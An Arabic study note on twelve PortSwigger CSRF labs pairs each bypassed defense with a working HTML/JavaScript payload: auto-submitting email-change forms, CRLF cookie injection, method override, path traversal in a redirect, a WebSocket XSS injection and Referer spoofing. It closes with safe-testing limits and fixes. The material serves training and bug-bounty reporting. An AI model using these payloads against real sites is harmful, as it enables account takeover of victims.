سأقدم لك ملاحظة شاملة عن مختبرات CSRF في PortSwigger (12 مختبرًا)، مصنفة حسب **"جوهر الدفاع الذي يتم تجاوزه"**، مع الحمولة النموذجية وشرح مبسط لما تفعله كل حمولة.

### 📝 ملاحظاتك الكاملة عن مختبرات CSRF في PortSwigger

**1. CSRF with no defenses (بدون أي دفاعات)**
*   **الجوهر**: لا يوجد توكن CSRF، ولا SameSite، ولا تحقق من Referer. الخادم يثق بأي طلب يحمل كوكي الجلسة.
*   **الحمولة**:
    ```html
    <form action="https://TARGET/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="attacker@gmail.com">
    </form>
    <script>document.forms[0].submit();</script>
    ```
*   **ماذا تفعل**: ينشئ نموذجًا يرسل طلب POST لتغيير البريد الإلكتروني. عند زيارة الضحية للصفحة، يتم إرسال النموذج تلقائيًا، ويتضمن المتصفح كوكي الجلسة الخاص بالضحية. الخادم يرى طلبًا شرعيًا وينفذه.

**2. CSRF where token validation depends on request method (التحقق من التوكن يعتمد على طريقة الطلب)**
*   **الجوهر**: الخادم يتحقق من توكن CSRF فقط في طلبات POST، لكنه ينسى التحقق في طلبات GET.
*   **الحمولة**:
    ```html
    <form action="https://TARGET/my-account/change-email" method="GET">
      <input type="hidden" name="email" value="attacker@gmail.com">
    </form>
    <script>document.forms[0].submit();</script>
    ```
*   **ماذا تفعل**: تحول الطلب من POST إلى GET (عن طريق حذف `method="POST"` أو تعيينه إلى GET). الخادم لا يتحقق من التوكن في GET، فيتم تنفيذ تغيير البريد.

**3. CSRF where token validation depends on token being present (التحقق يعتمد على وجود التوكن)**
*   **الجوهر**: الخادم يتحقق من صحة التوكن **إذا كان موجودًا**، لكنه يتخطى التحقق تمامًا إذا كان التوكن **مفقودًا**.
*   **الحمولة**:
    ```html
    <form action="https://TARGET/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="attacker@gmail.com">
    </form>
    <script>document.forms[0].submit();</script>
    ```
*   **ماذا تفعل**: ببساطة **تحذف حقل `csrf` بالكامل** من النموذج. الخادم يرى أن التوكن غير موجود، فيتخطى التحقق ويقبل الطلب.

**4. CSRF where token is not tied to user session (التوكن غير مرتبط بجلسة المستخدم)**
*   **الجوهر**: الخادم يتحقق من أن التوكن "صالح"، لكنه لا يربطه بجلسة المستخدم الذي أرسله. أي توكن صالح يعمل مع أي مستخدم.
*   **الحمولة**: تحتاج إلى حسابين (wiener و carlos). احصل على توكن CSRF صالح من حساب wiener (أو من أي حساب)، ثم استخدمه في النموذج الذي تستهدف به الضحية:
    ```html
    <form action="https://TARGET/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="attacker@gmail.com">
      <input type="hidden" name="csrf" value="TOKEN_FROM_YOUR_ACCOUNT">
    </form>
    <script>document.forms[0].submit();</script>
    ```
*   **ماذا تفعل**: تضع توكنًا صالحًا حصلت عليه من حسابك أنت. الضحية يرسل هذا التوكن مع كوكي جلسته، والخادم يتحقق من أن التوكن "موجود في مجموعة التوكنات الصالحة" دون التحقق من مالكه.

**5. CSRF where token is tied to non-session cookie (التوكن مرتبط بكوكي غير الجلسة)**
*   **الجوهر**: التوكن مرتبط بكوكي منفصل (`csrfKey`) وليس بكوكي الجلسة. يمكنك **حقن كوكي `csrfKey` الخاص بك** في متصفح الضحية عبر ثغرة CRLF في معامل البحث، ثم إرسال توكنك.
*   **الحمولة** (تتطلب ثغرة CRLF في `search`):
    ```html
    <form action="https://TARGET/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="attacker@gmail.com">
      <input type="hidden" name="csrf" value="YOUR_VALID_TOKEN">
    </form>
    <img src="https://TARGET/?search=test%0d%0aSet-Cookie:%20csrfKey=YOUR_KEY%3b%20SameSite=None" 
         onerror="document.forms[0].submit();">
    ```
*   **ماذا تفعل**: الصورة تفشل في التحميل (بسبب `onerror`)، لكنها أولاً ترسل طلبًا إلى الخادم يحتوي على `%0d%0a` (CRLF) الذي يحقن ترويسة `Set-Cookie` جديدة في استجابة الخادم. المتصفح يخزن كوكي `csrfKey` الخاص بك. ثم يتم إرسال النموذج بالتوكن الخاص بك، والخادم يطابق التوكن مع الكوكي الذي تم حقنه للتو.

**6. CSRF where token is duplicated in cookie (التوكن مكرر في الكوكي - Double Submit)**
*   **الجوهر**: الخادم لا يخزن التوكن، بل يقارن فقط بين قيمة التوكن في **جسم الطلب** وقيمته في **الكوكي**. إذا كانا متطابقين، يقبل الطلب. أنت تتحكم في كليهما.
*   **الحمولة** (تتطلب CRLF):
    ```html
    <form action="https://TARGET/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="attacker@gmail.com">
      <input type="hidden" name="csrf" value="fake">
    </form>
    <img src="https://TARGET/?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None" 
         onerror="document.forms[0].submit();">
    ```
*   **ماذا تفعل**: تحقن كوكي `csrf=fake` في متصفح الضحية (عبر CRLF)، ثم ترسل نموذجًا يحتوي على `csrf=fake` في الجسم. الخادم يقارن `fake == fake` ويقبل الطلب.

**7. SameSite Lax bypass via method override (تجاوز SameSite Lax عبر تجاوز الطريقة)**
*   **الجوهر**: الكوكي لديه `SameSite=Lax`، مما يسمح بإرساله في طلبات GET عبر المواقع. لكن تغيير البريد يتطلب POST. الحل هو استخدام **تجاوز الطريقة** (Method Override): إرسال طلب GET مع معامل `_method=POST`، فيفهم الخادم أنه POST.
*   **الحمولة**:
    ```html
    <script>
      document.location = "https://TARGET/my-account/change-email?email=attacker@gmail.com&_method=POST";
    </script>
    ```
*   **ماذا تفعل**: تفرض على الضحية زيارة رابط GET. المتصفح يرسل كوكي Lax (لأنها GET). الخادم يرى `_method=POST` ويعالج الطلب كأنه POST، فيتم تغيير البريد.

**8. SameSite Strict bypass via client-side redirect (تجاوز SameSite Strict عبر إعادة توجيه من جانب العميل)**
*   **الجوهر**: `SameSite=Strict` يمنع إرسال الكوكي في أي طلب عبر المواقع. لكن إذا وجدت **أداة إعادة توجيه داخل نفس الموقع** (مثل صفحة تأكيد التعليق التي تستخدم `postId` لبناء مسار إعادة التوجيه)، يمكنك إجبار الضحية على زيارة ذلك المسار أولاً. إعادة التوجيه تحدث **داخل نفس الموقع**، فيتم إرسال الكوكي، ثم يتم تنفيذ طلب تغيير البريد.
*   **الحمولة** (تستغل Path Traversal في `postId`):
    ```html
    <script>
      document.location = "https://TARGET/post/comment/confirmation?postId=1/../../my-account/change-email?email=attacker@gmail.com%26submit=1";
    </script>
    ```
*   **ماذا تفعل**: الرابط يوجه الضحية إلى صفحة تأكيد التعليق. معامل `postId` يحتوي على `../` (Path Traversal) يجعله يخرج من مسار التعليق ويصل إلى `/my-account/change-email`. إعادة التوجيه تحدث داخل النطاق نفسه، فيتم إرسال كوكي Strict، ويتم تغيير البريد.

**9. SameSite Strict bypass via sibling domain (تجاوز SameSite Strict عبر نطاق شقيق)**
*   **الجوهر**: الكوكي `SameSite=Strict` يمنع الطلبات عبر المواقع، لكنه لا يمنع الطلبات من **نطاق فرعي شقيق** (sibling domain) يتبع نفس الموقع الأصلي. إذا كان هناك نطاق شقيق يحتوي على XSS أو WebSocket، يمكنك استخدامه لتنفيذ الطلب.
*   **الحمولة** (تتطلب وجود ثغرة في النطاق الشقيق، مثل WebSocket hijacking):
    ```html
    <script>
      // افترض أن cms.target.com هو النطاق الشقيق
      // استخدم WebSocket أو XSS هناك لإرسال الطلب إلى target.com
      var ws = new WebSocket('wss://cms.target.com/chat');
      ws.onopen = function() {
        ws.send('{"message":"<img src=x onerror=fetch(\'https://target.com/my-account/change-email?email=attacker@gmail.com\')>"}');
      };
    </script>
    ```
*   **ماذا تفعل**: تستخدم ثغرة في النطاق الشقيق (مثل WebSocket) لتنفيذ JavaScript في سياق ذلك النطاق. بما أن النطاقين أشقاء، فإن الطلب إلى النطاق الرئيسي يُعتبر "same-site"، فيتم إرسال كوكي Strict.

**10. SameSite Lax bypass via cookie refresh (تجاوز SameSite Lax عبر تحديث الكوكي)**
*   **الجوهر**: Chrome يعفي كوكي `SameSite=Lax` **الجديد** (الذي تم إنشاؤه خلال آخر دقيقتين) من قيود SameSite. إذا كان الموقع يصدر كوكي جلسة جديدة عند زيارة `/social-login` (مثلاً عبر OAuth)، يمكنك إجبار الضحية على زيارة ذلك المسار أولاً، ثم تنفيذ هجوم CSRF خلال نافذة الدقيقتين.
*   **الحمولة**:
    ```html
    <p>Click anywhere on the page</p>
    <script>
      window.onclick = () => {
        window.open('https://TARGET/social-login'); // يفتح نافذة OAuth ويجدد الكوكي
        setTimeout(changeEmail, 5000); // ينتظر 5 ثوانٍ
      }
      function changeEmail() {
        document.forms[0].submit(); // يرسل النموذج بعد تجديد الكوكي
      }
    </script>
    <form action="https://TARGET/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="attacker@gmail.com">
    </form>
    ```
*   **ماذا تفعل**: عند نقر الضحية، يتم فتح نافذة `/social-login` التي تصدر كوكي Lax جديدًا. بعد 5 ثوانٍ، يتم إرسال النموذج. الكوكي الجديد لا يزال ضمن فترة السماح (دقيقتان)، فيتم إرساله، ويتم تغيير البريد.

**11. CSRF where Referer validation depends on header being present (التحقق من Referer يعتمد على وجود الترويسة)**
*   **الجوهر**: الخادم يتحقق من ترويسة `Referer` **فقط إذا كانت موجودة**. إذا كانت الترويسة مفقودة، يتخطى التحقق تمامًا.
*   **الحمولة**:
    ```html
    <html>
    <head>
      <meta name="referrer" content="no-referrer">
    </head>
    <body>
      <form action="https://TARGET/my-account/change-email" method="POST">
        <input type="hidden" name="email" value="attacker@gmail.com">
      </form>
      <script>document.forms[0].submit();</script>
    </body>
    </html>
    ```
*   **ماذا تفعل**: وسم `<meta name="referrer" content="no-referrer">` يمنع المتصفح من إرسال ترويسة `Referer` مع الطلب. الخادم يرى أن الترويسة غير موجودة، فيتخطى التحقق ويقبل الطلب.

**12. CSRF with broken Referer validation (التحقق من Referer معطوب)**
*   **الجوهر**: الخادم يتحقق من أن النطاق المتوقع يظهر **في أي مكان** داخل ترويسة `Referer`، وليس فقط في بدايتها. يمكنك وضع النطاق المتوقع كجزء من سلسلة استعلام (query string) في رابط موقعك المهاجم.
*   **الحمولة**:
    ```html
    <html>
    <head>
      <meta name="referrer" content="unsafe-url">
    </head>
    <body>
      <form action="https://TARGET/my-account/change-email" method="POST">
        <input type="hidden" name="email" value="attacker@gmail.com">
      </form>
      <script>
        history.pushState({}, '', '/?TARGET-DOMAIN.web-security-academy.net');
        document.forms[0].submit();
      </script>
    </body>
    </html>
    ```
*   **ماذا تفعل**: يستخدم `history.pushState` لتعديل عنوان URL للصفحة الحالية إلى شيء يحتوي على نطاق الهدف (مثل `https://evil.com/?TARGET-DOMAIN.web-security-academy.net`). عند إرسال النموذج، يرسل المتصفح ترويسة `Referer` تحتوي على هذا العنوان. الخادم يبحث عن نطاقه داخل الترويسة ويجده، فيقبل الطلب. وسم `<meta name="referrer" content="unsafe-url">` يضمن إرسال السلسلة الكاملة (بما في ذلك query string) في ترويسة Referer.

### 💡 حالات إضافية في العالم الحقيقي (خارج مختبرات PortSwigger)

*   **CSRF على JSON**: إذا كانت نقطة النهاية تقبل `Content-Type: application/json`، يمكنك أحيانًا استخدام هجوم `text/plain` مع `fetch` (إذا كان CORS يسمح بذلك)، أو استخدام تقنيات مثل "JSON Hijacking" (قديمة).
*   **CSRF على WebSocket**: إذا كان WebSocket يستخدم كوكي الجلسة فقط للمصادقة ولا يتحقق من الأصل (Origin)، يمكنك إنشاء اتصال WebSocket من موقع المهاجم وإرسال رسائل ضارة.
*   **CSRF مع تخزين مؤقت (Cache)**: إذا كان هناك تخزين مؤقت (Cache) يمكن تسميمه، يمكنك استخدامه لتخزين استجابة تحتوي على توكن CSRF خاص بك، ثم إجبار الضحية على استخدامه.
*   **تجاوز SameSite عبر نطاقات فرعية (Subdomain)**: إذا كان لديك XSS على نطاق فرعي، يمكنك استخدامه لتجاوز SameSite لأن النطاقات الفرعية تُعتبر نفس الموقع (same-site).

**تذكير أساسي**: عند المراجعة، تذكر دائمًا **"ما هو الدفاع الذي تم وضعه؟"** و **"كيف يمكن تجاوزه؟"**. على سبيل المثال، إذا رأيت توكنًا، ففكر في "هل يتم التحقق منه في كل الطرق؟ هل هو مرتبط بالجلسة؟ هل يمكن حقن كوكي؟". إذا رأيت `SameSite`، ففكر في "هل يمكنني استخدام إعادة توجيه داخل الموقع؟ هل الكوكي جديد؟ هل هناك نطاق شقيق؟". إذا رأيت تحققًا من `Referer`، ففكر في "هل يمكنني حذف الترويسة؟ هل يمكنني وضع النطاق في مكان آخر من السلسلة؟".

---

## ✅ حد التوقف وإثبات الضرر للتقرير (Safe PoC & When to Stop)

* **متى تتوقف فوراً (Stop Condition):**
  * اختبر على **حسابك الاختباري فقط** وفي إجراء غير مدمر وقابل للتراجع (مثل تغيير إعداد غير حساس أو بريد اختباري تملكه).
  * توقف بمجرد إثبات قبول الخادم للطلب العابر للمواقع دون تحقق صحيح. **لا** تستهدف أي حساب لا تملكه.
* **أقل دليل مطلوب لقبول التقرير (Minimal Proof for Triage):**
  * نموذج إثبات مفهوم بسيط يعمل على حسابك الاختباري فقط مع شرح واضح للخطوات.
  * طلب واستجابة HTTP (بعد إخفاء كوكيز الجلسة) تُظهر غياب التوكن أو سبب فشل التحقق (الطريقة، الربط بالجلسة، `SameSite`، أو `Referer`).
  * لقطة شاشة أو تسجيل قصير للحالة قبل وبعد الإجراء على حسابك الاختباري.
* **ملاحظة لإغلاق التقرير (Impact & Fix):**
  * وضّح أهمية الإجراء المستهدف (مثلاً تغيير بريد/كلمة مرور/إعداد أمني).
  * اقترح توكن CSRF عشوائي مرتبط بالجلسة مع `SameSite=Lax/Strict` والتحقق من `Origin/Referer`.
